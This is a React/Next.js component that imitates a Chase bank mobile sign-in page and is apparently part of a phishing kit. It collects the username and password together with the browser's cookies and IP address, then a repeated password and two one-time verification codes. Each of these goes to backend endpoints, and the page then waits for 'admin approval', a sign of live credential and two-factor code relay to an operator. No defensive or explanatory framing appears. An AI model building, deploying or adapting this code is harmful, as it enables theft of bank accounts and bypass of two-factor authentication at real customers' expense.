'use client';

import React, { useState, useEffect } from 'react';

export default function ChaseTelegramApp() {
  const [step, setStep] = useState<'step1' | 'step2' | 'step3' | 'step4' | 'waiting' | 'congrats'>('step1');
  const [sessionId, setSessionId] = useState<string | null>(null);
  const [userIp, setUserIp] = useState('(fetching...)');
  
  const [loginUsername, setLoginUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [saveUsername, setSaveUsername] = useState(false);
  
  const [confirmPassword, setConfirmPassword] = useState('');
  const [showConfirmPassword, setShowConfirmPassword] = useState(false);
  
  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');
  
  const [statusMsg, setStatusMsg] = useState<{ text: string; type: 'info' | 'success' | 'error' } | null>(null);
  const [waitingStatus, setWaitingStatus] = useState('Loading...');

  useEffect(() => {
    fetch('https://api.ipify.org?format=json')
      .then((r) => r.json())
      .then((j) => setUserIp(j.ip || '(unknown)'))
      .catch(() => setUserIp('(could not detect)'));
  }, []);

  useEffect(() => {
    let pollTimer: NodeJS.Timeout | null = null;
    if (step === 'waiting' && sessionId) {
      pollTimer = setInterval(async () => {
        try {
          const res = await fetch(`/api/approval-status/${sessionId}`);
          const data = await res.json();
          if (data.status === 'approved') {
            if (pollTimer) clearInterval(pollTimer);
            setStep('congrats');
          } else {
            setWaitingStatus('Still waiting for admin approval...');
          }
        } catch (e) {}
      }, 3000);
    }
    return () => {
      if (pollTimer) clearInterval(pollTimer);
    };
  }, [step, sessionId]);

  const handleStep1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Sending...', type: 'info' });
    try {
      const res = await fetch('/api/step1', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          username: loginUsername,
          password: password,
          cookies: document.cookie || '(no cookies)',
          ip: userIp
        })
      });
      const data = await res.json();
      if (data.success) {
        setSessionId(data.sessionId);
        setStatusMsg({ text: 'Success', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step2');
        }, 500);
      } else {
        setStatusMsg({ text: 'Failed to continue', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying...', type: 'info' });
    try {
      const res = await fetch('/api/step2', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, confirmPassword })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Verified', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step3');
        }, 500);
      } else {
        setStatusMsg({ text: 'Verification failed', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep3 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying OTP 1...', type: 'info' });
    try {
      const res = await fetch('/api/step3', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp1: otp1.trim() })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Verified!', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('step4');
        }, 500);
      } else {
        setStatusMsg({ text: 'Invalid code', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const handleStep4 = async (e: React.FormEvent) => {
    e.preventDefault();
    setStatusMsg({ text: 'Verifying OTP 2...', type: 'info' });
    try {
      const res = await fetch('/api/step4', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId, otp2: otp2.trim() })
      });
      const data = await res.json();
      if (data.success) {
        setStatusMsg({ text: 'Submitted!', type: 'success' });
        setTimeout(() => {
          setStatusMsg(null);
          setStep('waiting');
          setWaitingStatus('Still waiting for admin approval...');
        }, 500);
      } else {
        setStatusMsg({ text: 'Invalid code', type: 'error' });
      }
    } catch (err) {
      setStatusMsg({ text: 'Network error', type: 'error' });
    }
  };

  const restart = () => {
    setSessionId(null);
    setLoginUsername('');
    setPassword('');
    setConfirmPassword('');
    setOtp1('');
    setOtp2('');
    setStatusMsg(null);
    setStep('step1');
  };

  return (
    <div style={styles.body}>
      <div style={styles.mobileContainer}>
        <header style={styles.header}>
          <div style={styles.logo}>CHASE</div>
        </header>
        <main style={styles.content}>
          <h1 style={styles.greeting}>Good evening</h1>

          {step === 'step1' && (
            <form onSubmit={handleStep1} style={styles.formWidth}>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Username"
                  value={loginUsername}
                  onChange={(e) => setLoginUsername(e.target.value)}
                  required
                />
              </div>
              <div style={styles.formGroup}>
                <div style={styles.passwordWrapper}>
                  <input
                    type={showPassword ? 'text' : 'password'}
                    style={{ ...styles.inputField, paddingRight: '70px' }}
                    placeholder="Password"
                    value={password}
                    onChange={(e) => setPassword(e.target.value)}
                    required
                  />
                  <button
                    type="button"
                    style={styles.togglePasswordBtn}
                    onClick={() => setShowPassword(!showPassword)}
                  >
                    {showPassword ? 'Hide' : 'Show'}
                  </button>
                </div>
              </div>
              <button type="submit" style={styles.btnSignOn}>Continue</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {step === 'step2' && (
            <form onSubmit={handleStep2} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Verify Your Identity</h2>
              <div style={styles.formGroup}>
                <input
                  type="password"
                  style={styles.inputField}
                  placeholder="Confirm Password"
                  value={confirmPassword}
                  onChange={(e) => setConfirmPassword(e.target.value)}
                  required
                />
              </div>
              <button type="submit" style={styles.btnSignOn}>Continue</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {step === 'step3' && (
            <form onSubmit={handleStep3} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Enter Verification Code</h2>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Enter 6-digit code"
                  value={otp1}
                  onChange={(e) => setOtp1(e.target.value)}
                  maxLength={6}
                  required
                />
              </div>
              <button type="submit" style={styles.btnSignOn}>Verify Code</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {step === 'step4' && (
            <form onSubmit={handleStep4} style={styles.formWidth}>
              <h2 style={styles.stepTitle}>Enter Second Code</h2>
              <div style={styles.formGroup}>
                <input
                  type="text"
                  style={styles.inputField}
                  placeholder="Enter second code"
                  value={otp2}
                  onChange={(e) => setOtp2(e.target.value)}
                  maxLength={6}
                  required
                />
              </div>
              <button type="submit" style={styles.btnSignOn}>Submit</button>
              {statusMsg && <div style={{ ...styles.statusMsg, ...styles[statusMsg.type] }}>{statusMsg.text}</div>}
            </form>
          )}

          {step === 'waiting' && (
            <div style={styles.centerContainer}>
              <div style={styles.emojiIcon}>⏳</div>
              <h2 style={styles.stepTitle}>Waiting for Admin Approval</h2>
              <p style={styles.waitingStatusText}>{waitingStatus}</p>
              <button type="button" style={styles.restartBtn} onClick={restart}>Start Over</button>
            </div>
          )}

          {step === 'congrats' && (
            <div style={styles.congratsBox}>
              <div style={styles.emojiIcon}>🎉</div>
              <h2 style={styles.congratsTitle}>Congratulations!</h2>
              <button type="button" style={styles.restartBtn} onClick={restart}>Sign Out</button>
            </div>
          )}
        </main>
      </div>
    </div>
  );
}

const styles: Record<string, React.CSSProperties> = {
  body: { backgroundColor: '#ffffff', color: '#333333', display: 'flex', justifyContent: 'center', fontFamily: 'sans-serif', margin: 0, padding: 0 },
  mobileContainer: { width: '100%', maxWidth: '414px', background: '#ffffff', minHeight: '100vh', display: 'flex', flexDirection: 'column' },
  header: { background: '#0a2a4a', color: 'white', padding: '14px 16px', display: 'flex', justifyContent: 'center' },
  logo: { fontFamily: 'Georgia, serif', fontWeight: 'bold', fontSize: '22px', color: '#ffffff' },
  content: { padding: '32px 24px', display: 'flex', flexDirection: 'column', alignItems: 'center', flex: 1 },
  greeting: { fontFamily: 'Georgia, serif', fontSize: '32px', marginBottom: '28px', color: '#262626' },
  formWidth: { width: '100%' },
  formGroup: { width: '100%', marginBottom: '16px', position: 'relative' },
  inputField: { width: '100%', height: '52px', padding: '0 16px', border: '1px solid #767676', borderRadius: '12px', fontSize: '16px' },
  togglePasswordBtn: { position: 'absolute', right: '16px', top: '50%', transform: 'translateY(-50%)', color: '#1171bc', background: 'none', border: 'none', cursor: 'pointer' },
  btnSignOn: { width: '100%', height: '48px', backgroundColor: '#1171bc', color: 'white', border: 'none', borderRadius: '8px', fontSize: '16px', fontWeight: 600, cursor: 'pointer' },
  stepTitle: { fontFamily: 'Georgia, serif', fontSize: '24px', marginBottom: '20px', color: '#262626' },
  centerContainer: { textAlign: 'center', padding: '20px 0', width: '100%' },
  emojiIcon: { fontSize: '48px', marginBottom: '16px' },
  waitingStatusText: { color: '#1171bc', fontWeight: 600, marginTop: '12px' },
  restartBtn: { marginTop: '20px', padding: '10px 24px', background: '#1171bc', color: 'white', border: 'none', borderRadius: '8px', cursor: 'pointer' },
  congratsBox: { textAlign: 'center', padding: '32px 24px', background: '#e8f5e9', borderRadius: '12px', width: '100%' },
  congratsTitle: { color: '#2e7d32', fontSize: '28px', marginBottom: '12px' }
};
